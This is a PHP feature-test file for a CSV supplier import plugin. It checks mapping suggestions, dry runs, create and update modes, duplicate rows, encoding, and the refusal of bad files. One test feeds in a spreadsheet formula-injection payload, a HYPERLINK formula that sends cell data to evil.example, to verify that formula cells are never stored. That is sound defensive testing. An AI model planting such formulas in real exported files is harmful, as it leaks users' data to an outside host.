<?php

declare(strict_types=1);

namespace Inventoros\Plugins\CsvImportExport\Tests\Feature;

use App\Models\Inventory\Supplier;
use Database\Factories\SupplierFactory;
use Inventoros\Plugins\CsvImportExport\Models\Run;
use Inventoros\Plugins\CsvImportExport\Models\RunError;
use Inventoros\Plugins\CsvImportExport\Tests\TestCase;

final class SuppliersImportTest extends TestCase
{
    private function suppliers(): \Illuminate\Database\Eloquent\Builder
    {
        return Supplier::withoutGlobalScopes()->where('organization_id', $this->organization->id);
    }

    public function test_a_supplier_cannot_be_changed_twice_using_code_then_name(): void
    {
        SupplierFactory::new()->create(['organization_id' => $this->organization->id, 'code' => 'NW', 'name' => 'Northwind']);
        $run = $this->import($this->admin, 'suppliers', $this->csv([
            ['code', 'name', 'phone'],
            ['NW', '', '555-0001'],
            ['', 'Northwind', '555-0002'],
        ]));

        $this->assertSame([1, 1], [$run->updated_count, $run->error_count]);
        $this->assertSame('555-0001', $this->suppliers()->sole()->phone);
    }

    public function test_uploading_suggests_a_mapping_from_the_headers(): void
    {
        $this->upload($this->admin, 'suppliers', $this->csv([
            ['Supplier Code', 'Vendor Name', 'E-mail', 'Postal Code', 'Something else'],
            ['S1', 'Northwind', 'a@example.com', '98101', 'x'],
        ]))->assertRedirect();

        $run = Run::query()->latest('id')->firstOrFail();

        $this->assertSame(Run::STATUS_UPLOADED, $run->status);
        $this->assertSame(['code' => 0, 'name' => 1, 'email' => 2, 'zip_code' => 3], $run->mapping);
        $this->assertSame('import.csv', $run->original_name);
    }

    public function test_the_dry_run_counts_rows_and_writes_nothing(): void
    {
        SupplierFactory::new()->create(['organization_id' => $this->organization->id, 'code' => 'S1', 'name' => 'Old name']);

        $run = $this->uploadAndCheck($this->admin, 'suppliers', $this->csv([
            ['code', 'name', 'email'],
            ['S1', 'New name', ''],
            ['S2', 'Globex', 'not-an-email'],
            ['S3', 'Initech', 'buy@initech.example'],
        ]));

        $this->assertSame(Run::STATUS_VALIDATED, $run->status);
        $this->assertSame(3, $run->total_rows);
        $this->assertSame(1, $run->created_count);
        $this->assertSame(1, $run->updated_count);
        $this->assertSame(1, $run->error_count);
        $this->assertSame('Old name', $this->suppliers()->where('code', 'S1')->value('name'));
        $this->assertSame(1, $this->suppliers()->count());

        $error = RunError::query()->where('run_id', $run->id)->firstOrFail();
        $this->assertSame(3, $error->row_number);
        $this->assertSame('email', $error->field);
    }

    public function test_importing_creates_and_updates_and_skips_rows_with_errors(): void
    {
        SupplierFactory::new()->create(['organization_id' => $this->organization->id, 'code' => 'S1', 'name' => 'Old name', 'phone' => '555-0000']);

        $run = $this->import($this->admin, 'suppliers', $this->csv([
            ['code', 'name', 'phone', 'currency', 'is_active'],
            ['S1', 'New name', '', 'eur', 'no'],
            ['S2', 'Globex', '555-1111', 'USD', 'yes'],
            ['S3', '', '555-2222', '', ''],
        ]));

        $this->assertSame(Run::STATUS_COMPLETED, $run->status, (string) $run->message);
        $this->assertSame(1, $run->created_count);
        $this->assertSame(1, $run->updated_count);
        $this->assertSame(1, $run->error_count);

        $updated = $this->suppliers()->where('code', 'S1')->firstOrFail();
        $this->assertSame('New name', $updated->name);
        $this->assertSame('555-0000', $updated->phone, 'a blank cell never erases a stored value');
        $this->assertSame('EUR', $updated->currency);
        $this->assertFalse($updated->is_active);

        $this->assertSame('Globex', $this->suppliers()->where('code', 'S2')->value('name'));
        $this->assertFalse($this->suppliers()->where('code', 'S3')->exists(), 'a new supplier needs a name');

        // The import replaces the dry run's errors: each problem is listed once.
        $this->assertSame(1, RunError::query()->where('run_id', $run->id)->count());
        $this->assertSame(RunError::PHASE_IMPORT, RunError::query()->where('run_id', $run->id)->value('phase'));
    }

    public function test_duplicate_rows_in_one_file_are_rejected(): void
    {
        $run = $this->import($this->admin, 'suppliers', $this->csv([
            ['code', 'name'],
            ['S1', 'First'],
            ['S1', 'Second'],
        ]));

        $this->assertSame(1, $run->created_count);
        $this->assertSame(1, $run->error_count);
        $this->assertSame('First', $this->suppliers()->where('code', 'S1')->value('name'));
        $this->assertStringContainsString('line 2', (string) RunError::query()->where('run_id', $run->id)->value('message'));
    }

    public function test_a_code_held_by_a_deleted_supplier_is_reported_not_crashed_on(): void
    {
        SupplierFactory::new()->create(['organization_id' => $this->organization->id, 'code' => 'GONE'])->delete();

        $run = $this->import($this->admin, 'suppliers', $this->csv([['code', 'name'], ['GONE', 'Back again']]));

        $this->assertSame(Run::STATUS_COMPLETED, $run->status);
        $this->assertSame(1, $run->error_count);
        $this->assertStringContainsString('deleted supplier', (string) RunError::query()->where('run_id', $run->id)->value('message'));
    }

    public function test_create_only_and_update_only_modes(): void
    {
        SupplierFactory::new()->create(['organization_id' => $this->organization->id, 'code' => 'S1', 'name' => 'Old']);
        $file = $this->csv([['code', 'name'], ['S1', 'Changed'], ['S2', 'New']]);

        $run = $this->import($this->admin, 'suppliers', $file, ['mode' => 'create_only']);
        $this->assertSame(1, $run->created_count);
        $this->assertSame(1, $run->unchanged_count);
        $this->assertSame('Old', $this->suppliers()->where('code', 'S1')->value('name'));

        $file = $this->csv([['code', 'name'], ['S1', 'Changed'], ['S3', 'Never']]);
        $run = $this->import($this->admin, 'suppliers', $file, ['mode' => 'update_only']);
        $this->assertSame(1, $run->updated_count);
        $this->assertSame(1, $run->error_count);
        $this->assertSame('Changed', $this->suppliers()->where('code', 'S1')->value('name'));
        $this->assertFalse($this->suppliers()->where('code', 'S3')->exists());
    }

    public function test_formula_cells_are_never_stored(): void
    {
        $this->import($this->admin, 'suppliers', $this->csv([
            ['code', 'name', 'notes'],
            ['S1', '=HYPERLINK("https://evil.example/?d="&A1,"Click")', '@SUM(1+1)'],
        ]));

        $supplier = $this->suppliers()->where('code', 'S1')->firstOrFail();
        $this->assertStringStartsNotWith('=', $supplier->name);
        $this->assertStringStartsNotWith('@', (string) $supplier->notes);
    }

    public function test_a_semicolon_separated_windows_1252_file_with_a_bom_is_read(): void
    {
        $content = "\xEF\xBB\xBF".'code;name;city'."\r\n".'S1;Caf'."\xE9".' Supplies;Montr'."\xE9".'al'."\r\n";

        $this->import($this->admin, 'suppliers', $content);

        $supplier = $this->suppliers()->where('code', 'S1')->firstOrFail();
        $this->assertSame('Café Supplies', $supplier->name);
        $this->assertSame('Montréal', $supplier->city);
    }

    public function test_the_mapping_must_identify_the_supplier(): void
    {
        $this->upload($this->admin, 'suppliers', $this->csv([['phone'], ['555']]))->assertRedirect();
        $run = Run::query()->latest('id')->firstOrFail();

        $this->actingAs($this->admin)
            ->post("/p/csv-import-export/actions/runs/{$run->id}/check", ['mapping' => ['phone' => '0']])
            ->assertSessionHasErrors('mapping');

        $this->assertSame(Run::STATUS_UPLOADED, $run->fresh()->status);
    }

    public function test_a_file_that_is_not_a_spreadsheet_is_refused(): void
    {
        $png = base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==');

        $this->upload($this->admin, 'suppliers', (string) $png, 'image.csv')->assertSessionHasErrors('file');
        $this->assertSame(0, Run::query()->count());
    }

    public function test_an_empty_file_is_refused(): void
    {
        $this->upload($this->admin, 'suppliers', '')->assertSessionHasErrors('file');
        $this->assertSame(0, Run::query()->count());
    }
}
